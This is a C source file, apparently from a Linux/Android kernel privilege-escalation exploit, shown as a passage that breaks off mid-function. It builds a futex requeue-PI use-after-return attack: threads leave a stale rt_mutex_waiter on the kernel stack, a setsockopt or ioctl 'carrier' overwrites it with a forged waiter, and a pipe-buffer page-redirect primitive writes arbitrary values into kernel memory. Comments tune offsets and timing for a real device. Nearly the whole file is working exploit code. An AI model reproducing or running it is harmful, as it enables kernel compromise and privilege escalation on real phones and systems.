#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <sched.h>
#include <signal.h>
#include <linux/futex.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <netinet/in.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "glstage.h"

/* M1 (acceptance): the device mcast carrier geometry is pinned.  Frame chain
 * SyS_setsockopt 0x60 -> sock_common_setsockopt 0x40 -> udp_setsockopt 0x30 ->
 * do_ip_setsockopt 0x1b0 with the 264-byte copy at sp+0x38 gives
 * D_c = 0x60+0x40+0x30+0x1b0-0x38 = 0x248, and the futex waiter sits at
 * D_W = 0xa0+0x220-0xd0 = 0x1f0, so the payload offset must be 0x58.
 * A wrong value here puts the fake waiter 0x40 above the real one and the
 * first device write faults on waiter->lock = NULL (review M1). */
#if defined(GL_CARRIER_MCAST)
_Static_assert(GL_WAITER_OFF == 0x58u,
	       "GL_WAITER_OFF must be 0x58 for the device mcast carrier "
	       "(D_c=0x248, D_W=0x1f0; see work/diag/E-CARRIER-CANDIDATES.md)");
_Static_assert(GL_CARRIER_LEN >= GL_WAITER_OFF + 0x60u,
	       "carrier payload too short to hold the fake rt_mutex_waiter");
#endif
#if defined(GL_DEVICE_BUILD) && !defined(GL_CARRIER_MCAST)
#error "device builds must use GL_CARRIER_MCAST: without it glstage falls back \
to the QEMU erec geometry (default GL_WAITER_OFF 0x380) and the fake waiter \
lands nowhere near the real one -- exactly the old ghostlock-devprobe accident. \
Define both -DGL_DEVICE_BUILD=1 and -DGL_CARRIER_MCAST=1."
#endif

#if defined(GL_DEVICE_BUILD) && defined(GL_PREWALK_DELAY_MS)
#error "GL_PREWALK_DELAY_MS is unsafe on device: device clang __schedule/do_notify_resume frame overwrites the futex waiter"
#endif
#if defined(GL_DEVICE_BUILD) && (defined(GL_TEST_PRE_CARRIER_ABORT) || defined(GL_TEST_RT_PREEMPT))
#error "GL_TEST_* hooks are forbidden in device builds"
#endif

#define EREC_WRITE_EVENT 0xad01
#define GL_FUTEX_TIMEOUT_MS 400
#define SCHED_BATCH_ID 3

/* One set of futex words PER CALL.
 *
 * gl_write() cannot reap its threads: the waiter has to keep spinning in user
 * space so nothing else is ever pushed on its kernel stack, and the owner is
 * parked inside FUTEX_LOCK_PI.  Reusing one pair of futex words therefore makes
 * the second call collide with the first call's still-live threads -- measured
 * on gl-cred-r24, where write 1 succeeded and write 2's CMP_REQUEUE_PI returned
 * 1 (Success) instead of -EDEADLK.  A fresh slot per call keeps them apart. */
#define GL_SLOTS 16
static uint32_t g_inner[GL_SLOTS], g_park[GL_SLOTS], g_target[GL_SLOTS];
static int g_slot_next;
/* ---- byte-granular write backend: pipe_write() merge branch ------------
 * Ported from route B (work/diag/pipe/exploit/src/glstage.c, BYTEZERO-OK 5/5).
 * Setup done once by gl_bytezero_init(); every gl_bytezero() call:
 *   1. write 4096B  -> a FULL buffer is appended (merge branch declines
 *                      because chars = 4096 & 4095 == 0),
 *   2. write off B  -> the next append is a slow-path buffer with
 *                      buf->offset = 0, buf->len = off (merge target = off),
 *   3. *(bufs + (nrbufs-1)) = PG(addr & ~0xfff)   [the 8-byte primitive],
 *   4. write 4B     -> merge branch copies 4 bytes to page offset off.
 * No close, ever: the pipe buffers now point at kernel pages, and
 * free_pipe_info() -> anon_pipe_buf_release() would put_page() them.
 *
 * ADDRESS ARITHMETIC: PG() only means anything for a linear-map address, so
 * GL_BZ_PAGE_OFFSET / GL_BZ_VMEMMAP must be the ones of the running kernel.
 * They are compile-time here (QEMU values); the device randomises the memory
 * layout (CONFIG_RANDOMIZE_MEMORY), so a device build must obtain them at run
 * time before arming -- see notes/PLAN-VMEMMAP-PIPE-LEAK.md.
 */
#ifndef GL_BZ_PAGE_OFFSET
#define GL_BZ_PAGE_OFFSET 0xffffffc000000000ULL
#endif
#ifndef GL_BZ_VMEMMAP
#define GL_BZ_VMEMMAP 0xffffffbf00000000ULL
#endif
#define GL_BZ_MAX_LOCKS 64

static struct {
	uint64_t bufs;
	uint64_t fake_task;
	uint64_t locks[GL_BZ_MAX_LOCKS];
	unsigned cap, nrbufs;
	int fd, hwfd, n_locks, next_lock, ready;
	unsigned char fill[4096];
} g_bz;

static uint64_t bz_pg(uint64_t va)
{
	uint64_t off = va - GL_BZ_PAGE_OFFSET;
	if (va < GL_BZ_PAGE_OFFSET || (off & 0xfff) || (off >> 6) >= (1ULL << 32))
		return 0;
	return GL_BZ_VMEMMAP | (off >> 6);
}

int gl_bytezero_init(uint64_t bufs_kva, int pipe_write_fd,
		     unsigned pipe_buffers, int hwlog_fd,
		     const uint64_t *locks, int n_locks, uint64_t fake_task)
{
	memset(&g_bz, 0, sizeof(g_bz));
	if (!bufs_kva || pipe_write_fd < 0 || pipe_buffers < 4 || !locks ||
	    n_locks <= 0)
		return -1;
	if (n_locks > GL_BZ_MAX_LOCKS)
		n_locks = GL_BZ_MAX_LOCKS;
	g_bz.bufs = bufs_kva;
	g_bz.fd = pipe_write_fd;
	g_bz.cap = pipe_buffers;
	g_bz.hwfd = hwlog_fd;
	g_bz.fake_task = fake_task;
	memcpy(g_bz.locks, locks, (size_t)n_locks * sizeof(uint64_t));
	g_bz.n_locks = n_locks;
	memset(g_bz.fill, 0x41, sizeof(g_bz.fill));
	g_bz.ready = 1;
	return 0;
}

int gl_bytezero_remaining(void)
{
	int by_locks, by_bufs;
	if (!g_bz.ready)
		return 0;
	by_locks = g_bz.n_locks - g_bz.next_lock;
	by_bufs = ((int)g_bz.cap - (int)g_bz.nrbufs) / 2;
	return by_locks < by_bufs ? by_locks : by_bufs;
}

void gl_bytezero_seed(unsigned nrbufs)
{
	if (g_bz.ready)
		g_bz.nrbufs = nrbufs;
}

int gl_bytezero(uint64_t addr, uint32_t value)
{
	uint64_t off = addr & 0xfffULL;
	uint64_t entry, page, lock;
	ssize_t w;

	if (!g_bz.ready)
		return -1;
	/* The merge target is buf->offset + buf->len, which the setup below
	 * makes equal to off; off == 0 cannot be produced by a write() and
	 * off + 4 > PAGE_SIZE leaves no room. */
	if (off < 1 || off > 4092)
		return -2;
	if (gl_bytezero_remaining() <= 0)
		return -3;

	/* 1. a FULL buffer (merge branch is skipped for 4096-byte writes). */
	w = write(g_bz.fd, g_bz.fill, 4096);
	if (w != 4096)
		return -4;
	g_bz.nrbufs++;

	/* 2. a fresh slow-path buffer with len == off. */
	w = write(g_bz.fd, g_bz.fill, (size_t)off);
	if (w != (ssize_t)off)
		return -5;
	g_bz.nrbufs++;

	/* 3. redirect that buffer's page at the known bufs address. */
	entry = g_bz.bufs + (uint64_t)(g_bz.nrbufs - 1) * 40u;
	page = bz_pg(addr & ~0xfffULL);
	if (!page)
		return -6;
	lock = g_bz.locks[g_bz.next_lock++];
	if (gl_write(lock, g_bz.fake_task, entry, page, g_bz.hwfd, 0) != 0)
		return -7;

	/* 4. merge write: 4 bytes at target page offset off. */
	w = write(g_bz.fd, &value, 4);
	if (w != 4)
		return -8;
	return 0;
}

/* ---- R8 per-slot waiter state -----------------------------------------
 * Every gl_write gets its own slot (never reused) and all cross-call state
 * (including the carrier payload and return codes) lives here.  The global
 * g_w_tid/g_carrier_* variables of R7 let a later call race an earlier still
 * spinning thread; R8 removes them.
 */
struct gl_wait_slot {
	volatile int created;       /* pthread_create(waiter) succeeded */
	volatile int ready;         /* W published w_tid/inner lock */
	volatile int o_started;     /* O holds target, W may enter futex */
	volatile int carrier_done;  /* W finished carrier or cancelled */
	volatile int abort;         /* main asks W not to send carrier */
	volatile int setup_err;     /* pthread_sigmask/lock/owner setup error */
	volatile int cmp_done;      /* main confirmed CMP_REQUEUE_PI -EDEADLK */
	volatile int walk_done;     /* main's sched_setattr walk has returned */
	volatile int w_tid;
	volatile int carrier_rc;
	volatile int carrier_errno;
	uint8_t carrier[GL_CARRIER_LEN];
};
static struct gl_wait_slot g_wslot[GL_SLOTS];

static int g_last_carrier_rc = -999;
static int g_last_carrier_errno = -1;

static cpu_set_t g_host_cpus;
static int g_host_cpus_ok;
static int g_pair_reuse_flag;

void gl_set_host_cpus(const cpu_set_t *mask)
{
	g_host_cpus_ok = 0;
	if (!mask)
		return;
	g_host_cpus = *mask;
	if (CPU_COUNT(&g_host_cpus) <= 0)
		return;
	g_host_cpus_ok = 1;
}

void gl_note_pair_reuse(void) { g_pair_reuse_flag = 1; }
int gl_pair_reused(void) { return g_pair_reuse_flag; }

/* --carrier-only pre-flight: run the futex dance and the carrier syscall on the
 * waiter thread, then stop BEFORE sched_setattr(). */
static int g_carrier_only;
static int g_hwfd = -1;
static int g_verbose;

static void put64(void *p, uint64_t v) { memcpy(p, &v, 8); }
static void put32(void *p, uint32_t v) { memcpy(p, &v, 4); }

static long fx(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2,
	       uint32_t v3)
{
	return syscall(SYS_futex, u, op, v, t, u2, v3);
}

static void gl_spin_forever(void)
{
	for (;;)
		__asm__ __volatile__("yield" ::: "memory");
}

static uint64_t mono_ns(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ull + (uint64_t)ts.tv_nsec;
}

#if defined(GL_TEST_RT_PREEMPT) && !defined(GL_DEVICE_BUILD)
static volatile int g_rt_pre_futex, g_rt_pre_ran, g_rt_pre_tid, g_rt_ready;
static volatile int g_rt_pre_cpu;
static void *gl_rt_preemptor(void *arg)
{
	(void)arg;
	prctl(PR_SET_NAME, "glrtpre", 0, 0, 0);
	int cpu = g_rt_pre_cpu;
	cpu_set_t one;
	CPU_ZERO(&one);
	CPU_SET(cpu, &one);
	if (sched_setaffinity(0, sizeof(one), &one) != 0)
		gl_spin_forever();
	g_rt_pre_tid = (int)syscall(SYS_gettid);
	__atomic_store_n(&g_rt_ready, 1, __ATOMIC_RELEASE);
	while (__atomic_load_n(&g_rt_pre_futex, __ATOMIC_ACQUIRE) == 0)
		fx((uint32_t *)&g_rt_pre_futex, FUTEX_WAIT, 0, NULL, NULL, 0);
	__atomic_store_n(&g_rt_pre_ran, 1, __ATOMIC_RELEASE);
	for (;;)
		pause();
	return NULL;
}
#endif

/* ---- carrier selection ------------------------------------------------- */
#ifdef GL_CARRIER_MCAST
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
static int g_mcast_fd = -1;
static void gl_carrier_prepare(void)
{
	if (g_mcast_fd < 0)
		g_mcast_fd = socket(AF_INET, SOCK_DGRAM, 0);
}
static int gl_carrier_send(void *buf, size_t len)
{
	if (g_mcast_fd < 0) {
		errno = EBADF;
		return -1;
	}
	return setsockopt(g_mcast_fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP,
			  buf, (socklen_t)len);
}
#else
static void gl_carrier_prepare(void)
{
}
static int gl_carrier_send(void *buf, size_t len)
{
	(void)len;
	return ioctl(g_hwfd, EREC_WRITE_EVENT, buf);
}
#endif

/* ---- the three participants ------------------------------------------- */

/* Sink-lock: after the exploit walk has completed, this thread (W) still has
 * a stale current->pi_blocked_on pointing at the forged waiter on its own
 * kernel stack (the CVE rollback cleared main's pi_blocked_on, not W's).
 * That stack slot is overwritten by later EL0 exception/IRQ frames, so any
 * later PI chain walk through W's pi_blocked_on (e.g. when the owner O is
 * woken out of FUTEX_LOCK_PI(inner) by the suspend freezer's fake signal,
 * futex_lock_pi -> rt_mutex_cleanup_proxy_lock -> remove_waiter -> chain
 * walk) dereferences garbage and panics the kernel.
 *
 * To clear it, W calls FUTEX_LOCK_PI(g_target[k]) after main's walk is done
 * (walk_done).  g_target[k] is owned by O, which is blocked in
 * FUTEX_LOCK_PI(g_inner[k]) (owned by W): task_blocks_on_rt_mutex overwrites
 * W->pi_blocked_on with a fresh rt_mutex_waiter on W's stack, the PI chain
 * walk detects the O->inner->W deadlock and returns -EDEADLK, and
 * futex_lock_pi's cleanup calls remove_waiter() in W's own context, which
 * executes current->pi_blocked_on = NULL.  From then on O's cleanup of the
 * inner lock sees owner W with pi_blocked_on == NULL, so next_lock is NULL
 * and no chain walk happens.
 *
 * No syscall other than the sink-lock futex is made here; the spin waiting
 * for walk_done is pure userspace (yield), so W's stack frame holding the
 * forged waiter is not clobbered during main's walk. */
static void gl_waiter_park(struct gl_wait_slot *s, int k)
{
	while (!__atomic_load_n(&s->walk_done, __ATOMIC_ACQUIRE))
		__asm__ __volatile__("yield" ::: "memory");
	if (__atomic_load_n(&s->cmp_done, __ATOMIC_ACQUIRE) &&
	    __atomic_load_n(&s->o_started, __ATOMIC_ACQUIRE)) {
		long r = fx(&g_target[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
		if (g_verbose)
			printf("[gl] W sink-lock(target)=%ld e=%d\n", r, errno);
	}
	gl_spin_forever();
}

static void *gl_waiter(void *arg)
{
	int k = (int)(long)arg;
	struct gl_wait_slot *s = &g_wslot[k];
	prctl(PR_SET_NAME, "glwait", 0, 0, 0);
	s->w_tid = (int)syscall(SYS_gettid);
	{
		sigset_t all;
		sigfillset(&all);
		int sm = pthread_sigmask(SIG_BLOCK, &all, NULL);
		if (sm != 0) {
			s->setup_err = sm;
			__atomic_store_n(&s->ready, 1, __ATOMIC_RELEASE);
			gl_spin_forever();
		}
	}
	g_inner[k] = 0;
	long r = fx(&g_inner[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] W LOCK_PI(inner)=%ld e=%d\n", r, errno);
	if (r != 0) {
		s->setup_err = errno ? errno : EIO;
		__atomic_store_n(&s->ready, 1, __ATOMIC_RELEASE);
		gl_spin_forever();
	}
	__atomic_store_n(&s->ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&s->o_started, __ATOMIC_ACQUIRE) &&
	       !__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE))
		;
	if (__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE))
		gl_spin_forever();

	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	ts.tv_nsec += (long)GL_FUTEX_TIMEOUT_MS * 1000000L;
	if (ts.tv_nsec >= 1000000000L) {
		ts.tv_sec++;
		ts.tv_nsec -= 1000000000L;
	}
	r = fx(&g_park[k], FUTEX_WAIT_REQUEUE_PI, 0, &ts, &g_target[k], 0);
	(void)r;

	/* No printf / no extra syscall here: the very next userspace action on
	 * the normal path must be the carrier syscall.  abort is checked first;
	 * a pre-CMP timeout (cmp_done==0) must NOT send the carrier because the
	 * requeue never happened.  With cmp_done==1, the normal exploit path
	 * returns from FUTEX_WAIT_REQUEUE_PI with -1/ETIMEDOUT after the
	 * EDEADLK rollback left the stale waiter -- carrier is mandatory then. */
	if (__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE)) {
		s->carrier_rc = -2;
		s->carrier_errno = ECANCELED;
		__atomic_store_n(&s->carrier_done, 1, __ATOMIC_RELEASE);
		gl_waiter_park(s, k);
	}
	if (!__atomic_load_n(&s->cmp_done, __ATOMIC_ACQUIRE)) {
		s->carrier_rc = -3;
		s->carrier_errno = ETIMEDOUT;
		__atomic_store_n(&s->carrier_done, 1, __ATOMIC_RELEASE);
		gl_spin_forever();
	}
	errno = 0;
	int crc = gl_carrier_send(s->carrier, GL_CARRIER_LEN);
	int cerr = errno;
	s->carrier_rc = crc;
	s->carrier_errno = cerr;
	__atomic_store_n(&s->carrier_done, 1, __ATOMIC_RELEASE);
	gl_waiter_park(s, k);
	return NULL;
}

static void *gl_owner(void *arg)
{
	int k = (int)(long)arg;
	struct gl_wait_slot *s = &g_wslot[k];
	prctl(PR_SET_NAME, "glown", 0, 0, 0);
	/* Block every maskable signal.  gl_owner ends up blocked in
	 * FUTEX_LOCK_PI(g_inner[k]) in TASK_INTERRUPTIBLE: any *real* signal
	 * pending on it makes rt_mutex_wait_proxy_lock() return -EINTR and
	 * futex_lock_pi() runs rt_mutex_cleanup_proxy_lock() -> remove_waiter()
	 * on the inner lock.  That is safe now: the sink-lock in gl_waiter_park
	 * cleared W's stale pi_blocked_on (see there), so remove_waiter sees
	 * owner W with pi_blocked_on == NULL and skips the chain walk.
	 * Note: the suspend freezer's fake_signal_wake_up() sets TIF_SIGPENDING
	 * regardless of the blocked mask, so this mask is only defense in depth
	 * against real signals; the actual crash fix is the sink-lock. */
	{
		sigset_t all;
		sigfillset(&all);
		int sm = pthread_sigmask(SIG_BLOCK, &all, NULL);
		if (sm != 0) {
			s->setup_err = sm;
			__atomic_store_n(&s->o_started, 1, __ATOMIC_RELEASE);
			gl_spin_forever();
		}
	}
	g_target[k] = 0;
	long r = fx(&g_target[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] O LOCK_PI(target)=%ld e=%d\n", r, errno);
	if (r != 0) {
		s->setup_err = errno ? errno : EIO;
		__atomic_store_n(&s->o_started, 1, __ATOMIC_RELEASE);
		gl_spin_forever();
	}
	if (__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE))
		gl_spin_forever();
	__atomic_store_n(&s->o_started, 1, __ATOMIC_RELEASE);
	usleep(30000);
	if (__atomic_load_n(&s->abort, __ATOMIC_ACQUIRE))
		gl_spin_forever();
	r = fx(&g_inner[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] O LOCK_PI(inner)=%ld e=%d (blocks)\n", r, errno);
	for (;;)
		pause();
	return NULL;
}

/* ---- status parsing / CPU selection ----------------------------------- */

struct gl_status_info {
	char state;
	uint64_t sigpnd, shdpnd, vol, nv;
};

static int gl_parse_status(const char *buf, struct gl_status_info *si)
{
	unsigned got = 0;
	struct gl_status_info t;
	memset(&t, 0, sizeof(t));
	t.state = '?';
	const char *p = buf;
	while (p && *p) {
		if (!strncmp(p, "State:", 6)) {
			const char *q = p + 6;
			while (*q == ' ' || *q == '\t')
				q++;
			t.state = *q;
			got |= 1u;
		} else if (!strncmp(p, "SigPnd:", 7)) {
			t.sigpnd = strtoull(p + 7, NULL, 16);
			got |= 2u;
		} else if (!strncmp(p, "ShdPnd:", 7)) {
			t.shdpnd = strtoull(p + 7, NULL, 16);
			got |= 4u;
		} else if (!strncmp(p, "voluntary_ctxt_switches:", 24)) {
			t.vol = strtoull(p + 24, NULL, 10);
			got |= 8u;
		} else if (!strncmp(p, "nonvoluntary_ctxt_switches:", 27)) {
			t.nv = strtoull(p + 27, NULL, 10);
			got |= 16u;
		}
		const char *nl = strchr(p, '\n');
		if (!nl)
			break;
		p = nl + 1;
	}
	if (got != 31u)
		return -1;
	*si = t;
	return 0;
}

static int gl_read_status_fd(int fd, struct gl_status_info *si)
{
	char buf[4096];
	ssize_t n = pread(fd, buf, sizeof(buf) - 1, 0);
	if (n <= 0)
		return -1;
	buf[n] = 0;
	return gl_parse_status(buf, si);
}

struct gl_sched_attr {
	uint32_t size;
	uint32_t sched_policy;
	uint64_t sched_flags;
	int32_t sched_nice;
	uint32_t sched_priority;
	uint64_t sched_runtime;
	uint64_t sched_deadline;
	uint64_t sched_period;
};

static int gl_select_main_cpu(int *main_cpu)
{
	if (!g_host_cpus_ok || CPU_COUNT(&g_host_cpus) < 3)
		return -1;
	int mc = sched_getcpu();
	if (mc < 0 || mc >= CPU_SETSIZE || !CPU_ISSET(mc, &g_host_cpus))
		return -1;
	*main_cpu = mc;
	return 0;
}

/* Pin `tid` to exactly one CPU.  On the device CONFIG_CORE_CTRL's
 * core_ctl_spread_affinity() expands a mask that is a subset of the first
 * cluster (observed: {6}->{4,5,6}, {7}->{4,5,7}; CPUs 0-5 stay singleton).
 * Read back and require the exact singleton; callers skip any CPU whose
 * request expands so waiter/park/main remain genuinely disjoint. */
static int gl_affinity_exact_singleton(int tid, int cpu)
{
	cpu_set_t one, back;
	CPU_ZERO(&one);
	CPU_ZERO(&back);
	CPU_SET(cpu, &one);
	if (sched_setaffinity(tid, sizeof(one), &one) != 0)
		return -1;
	if (sched_getaffinity(tid, sizeof(back), &back) != 0)
		return -1;
	if (CPU_COUNT(&back) != 1 || !CPU_ISSET(cpu, &back))
		return -1;
	return 0;
}

/* Pick two distinct CPUs (other than main_cpu) whose affinity requests are
 * exact singletons, and leave `tid` pinned to the chosen waiter CPU. */
static int gl_pick_exact_cpus(int tid, int main_cpu, int *waiter_cpu,
			      int *park_cpu)
{
	int wc = -1, pc = -1;
	for (int c = CPU_SETSIZE - 1; c >= 0; --c) {
		if (c == main_cpu || !CPU_ISSET(c, &g_host_cpus))
			continue;
		if (gl_affinity_exact_singleton(tid, c) != 0)
			continue;
		if (wc < 0) {
			wc = c;
		} else {
			pc = c;
			break;
		}
	}
	if (wc < 0 || pc < 0)
		return -1;
	if (gl_affinity_exact_singleton(tid, wc) != 0)
		return -1;
	*waiter_cpu = wc;
	*park_cpu = pc;
	return 0;
}

/* print the waiter-armed line only after baseline checks pass */
static int gl_open_task_status(int tid)
{
	char path[128];
	snprintf(path, sizeof(path), "/proc/self/task/%d/status", tid);
	return open(path, O_RDONLY | O_CLOEXEC);
}

/* Remove the nice -20 boost and move the parked waiter off waiter_cpu.
 * Never uses tid 0: main must check created && w_tid > 0 first. */
static void gl_park_waiter(struct gl_wait_slot *s, int nice_set, int park_cpu,
			   int set_abort)
{
	/* Any path that parks the waiter also releases it to clear its stale
	 * pi_blocked_on (sink-lock, see gl_waiter_park).  On the normal path
	 * main already stored walk_done right after sched_setattr returned. */
	__atomic_store_n(&s->walk_done, 1, __ATOMIC_RELEASE);
	if (set_abort)
		__atomic_store_n(&s->abort, 1, __ATOMIC_RELEASE);
	if (!__atomic_load_n(&s->created, __ATOMIC_ACQUIRE))
		return;
	int tid = s->w_tid;
	if (tid <= 0)
		return;
	if (nice_set)
		setpriority(PRIO_PROCESS, (id_t)tid, 0);
	if (park_cpu >= 0) {
		cpu_set_t one;
		CPU_ZERO(&one);
		CPU_SET(park_cpu, &one);
		sched_setaffinity(tid, sizeof(one), &one);
	}
}

/* pre-CMP abort: no CMP_REQUEUE_PI, no carrier, no walk.  W is either already
 * woken with rc=-3 early timeout, or sleeping in FUTEX_WAIT_REQUEUE_PI and will
 * wake on its 400ms timeout, see abort, publish rc=-2/ECANCELED and stop. */
static void gl_pre_cmp_abort(struct gl_wait_slot *s, int sfd, int nice_set,
			     int park_cpu)
{
	int ab = __atomic_load_n(&s->abort, __ATOMIC_ACQUIRE);
	int done = __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE);
	printf("[gl] PRE-CARRIER-ABORT: skipping CMP_REQUEUE_PI "
	       "(abort=%d carrier_done=%d)\n", ab, done);
	fflush(stdout);
	if (!done) {
		__atomic_store_n(&s->abort, 1, __ATOMIC_RELEASE);
		uint64_t deadline = mono_ns() + 1000000000ull;
		while (!__atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE) &&
		       mono_ns() < deadline)
			usleep(1000);
		done = __atomic_load_n(&s->carrier_done, __ATOMIC_ACQUIRE);
		if (!done) {
			printf("[gl] PRE-CARRIER-ABORT timeout-skip "
			       "(W never entered futex or did not wake)\n");
			fflush(stdout);
		} else if (s->carrier_rc == -2 &&
			   s->carrier_errno == ECANCELED) {
			printf("[gl] PRE-CARRIER-ABORT timeout-ok "
			       "carrier_rc=-2 errno=ECANCELED\n");
			fflush(stdout);
		} else if (s->carrier_rc == -3) {
			printf("[gl] PRE-CARRIER-ABORT early-timeout rc=-3 "
			       "errno=%d\n", s->carrier_errno);
			fflush(stdout);
		} else {
			printf("[gl] PRE-CARRIER-ABORT FAIL rc=%d errno=%d\n",
			       s->carrier_rc, s->carrier_errno);
			fflush(stdout);
		}
	} else if (s->carrier_rc == -3) {
		printf("[gl] PRE-CARRIER-ABORT early-timeout rc=-3 errno=%d\n",
		       s->carrier_errno);
		fflush(stdout);
	} else {
		printf("[gl] PRE-CARRIER-ABORT carrier-already-done rc=%d "
		       "errno=%d\n", s->carrier_rc, s->carrier_errno);
		fflush(stdout);
	}
	g_last_carrier_rc = s->carrier_rc;
	g_last_carrier_errno = s->carrier_errno;
	gl_park_waiter(s, nice_set, park_cpu, 1);
	if (sfd >= 0)
		close(sfd);
	if (s->created && s->w_tid > 0)
		printf("[gl] PRE-CARRIER-ABORT cleanup=ok\n");
	else
		printf("[gl] PRE-CARRIER-ABORT cleanup=skip (no thread)\n");
	fflush(stdout);
}

/* ---- the write -------------------------------------------------------- */

void gl_carrier_only(int on)
{
	g_carrier_only = on;
}

#ifdef GL_R9_SUPERVISOR
/* R9 runtime invariant (device-only build): once glstage is entered, or once
 * FUTEX_CMP_REQUEUE_PI has been issued, the process must never return the
 * "safe pre-walk retry" exit code 42 (its W/O threads carry a stale waiter /
 * PI tree state on their stacks).  The supervisor's r9_retry_code() parks
 * instead of retrying when either flag is set. */
static volatile int g_glstage_entered;
static volatile int g_cmp_started;
int gl_glstage_entered(void)
{
	return __atomic_load_n(&g_glstage_entered, __ATOMIC_ACQUIRE);
}
int gl_cmp_started(void)
{
	return __atomic_load_n(&g_cmp_started, __ATOMIC_ACQUIRE);
}
#endif

static int gl_write_common(uint64_t fake_lock, uint64_t fake_task,
			   uint64_t pc, uint64_t rb_right, uint64_t rb_left,
			   int hwlog_fd, int verbose)
{
	g_verbose = verbose;
	g_hwfd = hwlog_fd;

	/* R8 fail-closed pair guard: before any slot/thread/carrier/walk work. */
	if (!g_carrier_only &&
	    (gl_pair_reused() || fake_lock == 0 || fake_task == 0)) {
		printf("[gl] ABORT-PAIR-REUSE: refusing gl_write "
		       "(pair_reused=%d fake_lock=%#llx fake_task=%#llx)\n",
		       gl_pair_reused(), (unsigned long long)fake_lock,
		       (unsigned long long)fake_task);
		fflush(stdout);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
#ifdef GL_R9_SUPERVISOR
	__atomic_store_n(&g_glstage_entered, 1, __ATOMIC_RELEASE);
#endif

	int main_cpu = -1, waiter_cpu = -1, park_cpu = -1;
	if (gl_select_main_cpu(&main_cpu) != 0) {
		printf("[gl] ABORT-CPU-MASK: cached host mask missing/invalid "
		       "(ok=%d count=%d) -- refusing gl_write\n",
		       g_host_cpus_ok,
		       g_host_cpus_ok ? CPU_COUNT(&g_host_cpus) : 0);
		fflush(stdout);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}

	if (g_slot_next >= GL_SLOTS) {
		printf("[gl] ABORT-SLOT-EXHAUSTED: no free waiter slot "
		       "(%d/%d)\n", g_slot_next, GL_SLOTS);
		fflush(stdout);
		return -1;
	}
	int slot = g_slot_next++;
	struct gl_wait_slot *s = &g_wslot[slot];
	memset(s, 0, sizeof(*s));
	g_inner[slot] = g_park[slot] = g_target[slot] = 0;

	uint8_t *w = s->carrier + GL_WAITER_OFF;
	put64(w + 0x00, pc);
	put64(w + 0x08, rb_right);
	put64(w + 0x10, rb_left);
	put64(w + 0x18, 0);
	put64(w + 0x20, 0);
	put64(w + 0x28, 0);
	put64(w + 0x30, fake_task);
	put64(w + 0x38, fake_lock);
	put32(w + 0x40, 0);
	put32(w + 0x44, 0);
	put32(w + 0x48, 3);
	put32(w + 0x4c, 0);
	put32(w + 0x50, 0);
	put32(w + 0x54, 0);
	put64(w + 0x58, 0);

	gl_carrier_prepare();

	/* pin main to its current CPU; O inherits this singleton mask */
	{
		cpu_set_t one, back;
		CPU_ZERO(&one);
		CPU_ZERO(&back);
		CPU_SET(main_cpu, &one);
		if (sched_setaffinity(0, sizeof(one), &one) != 0 ||
		    sched_getaffinity(0, sizeof(back), &back) != 0 ||
		    CPU_COUNT(&back) != 1 ||
		    !CPU_ISSET(main_cpu, &back)) {
			printf("[gl] ABORT-MAIN-PIN: main_cpu=%d errno=%d\n",
			       main_cpu, errno);
			fflush(stdout);
			g_last_carrier_rc = -999;
			g_last_carrier_errno = -1;
			return -1;
		}
	}

	pthread_t wt, ot;
	if (pthread_create(&wt, NULL, gl_waiter, (void *)(long)slot) != 0) {
		if (verbose)
			printf("[gl] pthread_create(waiter) failed\n");
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
	__atomic_store_n(&s->created, 1, __ATOMIC_RELEASE);

	/* wait for W ready + setup checks (main sleeps so W runs on main_cpu) */
	uint64_t deadline = mono_ns() + 2000000000ull;
	while (!__atomic_load_n(&s->ready, __ATOMIC_ACQUIRE) &&
	       mono_ns() < deadline)
		usleep(1000);
	if (!__atomic_load_n(&s->ready, __ATOMIC_ACQUIRE) ||
	    __atomic_load_n(&s->setup_err, __ATOMIC_ACQUIRE) != 0) {
		int se = __atomic_load_n(&s->setup_err, __ATOMIC_ACQUIRE);
		printf("[gl] ABORT-WAITER-SETUP: ready=%d setup_err=%d\n",
		       __atomic_load_n(&s->ready, __ATOMIC_ACQUIRE), se);
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		g_last_carrier_rc = -999;
		g_last_carrier_errno = -1;
		return -1;
	}
	int wtid = s->w_tid;
	if (wtid <= 0) {
		printf("[gl] ABORT-WAITER-TID: invalid tid %d\n", wtid);
		fflush(stdout);
		gl_park_waiter(s, 0, park_cpu, 1);
		return -1;
	}

	/* move W from main_cpu to an exact-singleton waiter_cpu, skipping any
	 * core_ctl-expanded candidates (6/7 on device); pick a distinct exact
	 * singleton park_cpu as well. */
	if (gl_pick_exact_cpus(wtid, main_cpu, &waiter_cpu, &park_cpu) != 0) {
		printf("[gl] ABORT-WAITER-AFFINITY: tid=%d main_cpu=%d "
		       "no two exact-singleton CPUs errno=%d\n",
		       wtid, main_cpu, errno);
